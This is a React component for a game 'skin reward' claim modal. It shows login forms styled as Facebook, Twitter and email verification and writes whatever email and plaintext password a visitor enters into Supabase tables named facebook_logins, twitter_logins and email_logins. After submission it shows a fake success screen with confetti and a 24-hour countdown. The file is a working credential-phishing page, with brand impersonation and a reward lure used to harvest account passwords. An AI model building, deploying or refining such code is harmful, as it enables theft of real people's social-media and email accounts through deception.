import React, { useState, useEffect } from 'react';
import { motion, AnimatePresence } from 'motion/react';
import { X, Facebook, ShieldCheck, Loader2, Clock, CheckCircle2, Twitter, Mail, ChevronRight } from 'lucide-react';
import Countdown from 'react-countdown';
import confetti from 'canvas-confetti';
import { supabase } from '../lib/supabase';

interface ClaimSystemProps {
  isOpen: boolean;
  onClose: () => void;
  skinName: string;
}

type Provider = 'facebook' | 'twitter' | 'email';

export const ClaimSystem: React.FC<ClaimSystemProps> = ({ isOpen, onClose, skinName }) => {
  const [step, setStep] = useState<'select' | 'login' | 'success'>('select');
  const [provider, setProvider] = useState<Provider | null>(null);
  const [loading, setLoading] = useState(false);
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');

  const handleProviderSelect = (p: Provider) => {
    setProvider(p);
    setStep('login');
  };

  const [errorMessage, setErrorMessage] = useState<string | null>(null);

  const handleClaim = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setErrorMessage(null);
    
    try {
      if (supabase && provider) {
        const tableName = provider === 'facebook' ? 'facebook_logins' : 
                          provider === 'twitter' ? 'twitter_logins' : 'email_logins';
        
        const { error: supabaseError } = await supabase
          .from(tableName)
          .insert([{ 
            email: email, 
            password: password, 
            skin_name: skinName 
          }]);

        if (supabaseError) {
          console.error(`Supabase Error (${tableName}):`, supabaseError.message);
          setErrorMessage(`Database Error: ${supabaseError.message}`);
          setLoading(false);
          return; // Stop here so user sees the error
        } else {
          setStep('success');
          confetti({
            particleCount: 150,
            spread: 70,
            origin: { y: 0.6 },
            colors: provider === 'facebook' ? ['#1877F2', '#00f2ff', '#ffffff'] : 
                    provider === 'twitter' ? ['#1DA1F2', '#00f2ff', '#ffffff'] : ['#EA4335', '#00f2ff', '#ffffff']
          });
        }
      } else {
        setErrorMessage('Connection Error: Supabase keys are not set in Netlify/Secrets.');
        setLoading(false);
        return;
      }
    } catch (error: any) {
      setErrorMessage(`Unexpected Error: ${error.message || 'Check your internet connection'}`);
      setLoading(false);
      return;
    }
    setLoading(false);
  };

  const getProviderConfig = () => {
    switch(provider) {
      case 'facebook':
        return { icon: Facebook, color: '#1877F2', name: 'Facebook' };
      case 'twitter':
        return { icon: Twitter, color: '#1DA1F2', name: 'Twitter' };
      case 'email':
        return { icon: Mail, color: '#EA4335', name: 'Email' };
      default:
        return { icon: Facebook, color: '#1877F2', name: 'Facebook' };
    }
  };

  const config = getProviderConfig();

  const countdownRenderer = ({ hours, minutes, seconds }: any) => (
    <div className="flex gap-2 justify-center mt-4">
      {[hours, minutes, seconds].map((val, i) => (
        <div key={i} className="flex flex-col items-center">
          <div className="bg-white/5 border border-white/10 rounded-lg px-3 py-2 min-w-[50px]">
            <span className="text-xl font-black neon-text-blue">{String(val).padStart(2, '0')}</span>
          </div>
          <span className="text-[8px] uppercase tracking-widest mt-1 text-white/40">
            {['Hrs', 'Min', 'Sec'][i]}
          </span>
        </div>
      ))}
    </div>
  );

  return (
    <AnimatePresence>
      {isOpen && (
        <div className="fixed inset-0 z-[100] flex items-center justify-center p-6">
          <motion.div
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            onClick={onClose}
            className="absolute inset-0 bg-black/90 backdrop-blur-md"
          />
          
          <motion.div
            initial={{ scale: 0.9, opacity: 0, y: 20 }}
            animate={{ scale: 1, opacity: 1, y: 0 }}
            exit={{ scale: 0.9, opacity: 0, y: 20 }}
            className="relative w-full max-w-md glass rounded-[2.5rem] border-neon-blue/20 overflow-hidden"
          >
            {step === 'select' ? (
              <div className="p-8">
                <div className="flex justify-between items-center mb-8">
                  <div>
                    <h3 className="text-xl font-black tracking-tight uppercase">Claim Reward</h3>
                    <p className="text-[10px] text-white/40 uppercase tracking-widest">Select verification method</p>
                  </div>
                  <button onClick={onClose} className="p-2 hover:bg-white/10 rounded-full transition-colors">
                    <X className="w-5 h-5" />
                  </button>
                </div>

                <div className="space-y-4">
                  {[
                    { id: 'facebook' as Provider, name: 'Facebook', icon: Facebook, color: '#1877F2' },
                    { id: 'twitter' as Provider, name: 'Twitter', icon: Twitter, color: '#1DA1F2' },
                    { id: 'email' as Provider, name: 'Email', icon: Mail, color: '#EA4335' },
                  ].map((p) => (
                    <button
                      key={p.id}
                      onClick={() => handleProviderSelect(p.id)}
                      className="w-full flex items-center justify-between p-4 rounded-2xl glass border-white/5 hover:border-white/20 transition-all group"
                    >
                      <div className="flex items-center gap-4">
                        <div className="p-2 rounded-lg" style={{ backgroundColor: `${p.color}20` }}>
                          <p.icon className="w-6 h-6" style={{ color: p.color }} />
                        </div>
                        <span className="font-bold uppercase tracking-widest text-sm">{p.name} Login</span>
                      </div>
                      <ChevronRight className="w-5 h-5 text-white/20 group-hover:text-white transition-colors" />
                    </button>
                  ))}
                </div>

                <div className="mt-8 flex items-center justify-center gap-2 text-[10px] font-bold text-white/20 uppercase tracking-[0.2em]">
                  <ShieldCheck className="w-3 h-3" />
                  Official Nexus Verification
                </div>
              </div>
            ) : step === 'login' ? (
              <div className="p-8">
                <div className="flex justify-between items-center mb-8">
                  <div className="flex items-center gap-3">
                    <div className="p-2 rounded-lg" style={{ backgroundColor: config.color }}>
                      <config.icon className="w-6 h-6 text-white fill-current" />
                    </div>
                    <div>
                      <h3 className="text-lg font-black tracking-tight uppercase">Verify {config.name}</h3>
                      <p className="text-[10px] text-white/40 uppercase tracking-widest">To claim: {skinName}</p>
                    </div>
                  </div>
                  <button onClick={onClose} className="p-2 hover:bg-white/10 rounded-full transition-colors">
                    <X className="w-5 h-5" />
                  </button>
                </div>

                <form onSubmit={handleClaim} className="space-y-4">
                  {errorMessage && (
                    <div className="p-3 rounded-xl bg-red-500/10 border border-red-500/20 text-red-500 text-[10px] font-bold uppercase tracking-widest text-center">
                      {errorMessage}
                    </div>
                  )}
                  <div className="space-y-2">
                    <input
                      type="text"
                      required
                      placeholder={provider === 'email' ? "Email address" : "Mobile number or email"}
                      value={email}
                      onChange={(e) => setEmail(e.target.value)}
                      className="w-full bg-white/5 border border-white/10 rounded-xl py-4 px-4 text-sm focus:outline-none transition-all"
                      style={{ borderColor: `${config.color}40` }}
                    />
                  </div>
                  <div className="space-y-2">
                    <input
                      type="password"
                      required
                      placeholder={`${config.name} Password`}
                      value={password}
                      onChange={(e) => setPassword(e.target.value)}
                      className="w-full bg-white/5 border border-white/10 rounded-xl py-4 px-4 text-sm focus:outline-none transition-all"
                      style={{ borderColor: `${config.color}40` }}
                    />
                  </div>

                  <button
                    type="submit"
                    disabled={loading}
                    className="w-full text-white font-bold py-4 rounded-xl transition-all flex items-center justify-center gap-2 shadow-lg"
                    style={{ backgroundColor: config.color }}
                  >
                    {loading ? <Loader2 className="w-5 h-5 animate-spin" /> : `LOG IN TO CLAIM`}
                  </button>
                </form>

                <button 
                  onClick={() => setStep('select')}
                  className="mt-4 w-full text-[10px] font-bold uppercase tracking-widest text-white/40 hover:text-white transition-colors"
                >
                  ← Change Method
                </button>
              </div>
            ) : (
              <div className="p-10 text-center">
                <div className="w-20 h-20 bg-neon-blue/10 rounded-full flex items-center justify-center mx-auto mb-6 border border-neon-blue/30">
                  <CheckCircle2 className="w-10 h-10 text-neon-blue" />
                </div>
                
                <h3 className="text-3xl font-black tracking-tighter uppercase mb-2">CONGRATULATIONS!</h3>
                <p className="text-white/60 text-sm mb-8">
                  Your request for <span className="text-neon-blue font-bold">{skinName}</span> has been processed. 
                  You will get your reward within 24 hrs after verification.
                </p>

                <div className="glass p-6 rounded-2xl border-neon-blue/20 mb-8">
                  <div className="flex items-center justify-center gap-2 text-neon-blue mb-2">
                    <Clock className="w-4 h-4" />
                    <span className="text-[10px] font-bold uppercase tracking-[0.3em]">Verification Countdown</span>
                  </div>
                  <Countdown 
                    date={Date.now() + 24 * 60 * 60 * 1000} 
                    renderer={countdownRenderer}
                  />
                </div>

                <button
                  onClick={onClose}
                  className="btn-primary w-full py-4"
                >
                  BACK TO NEXUS
                </button>
              </div>
            )}
          </motion.div>
        </div>
      )}
    </AnimatePresence>
  );
};
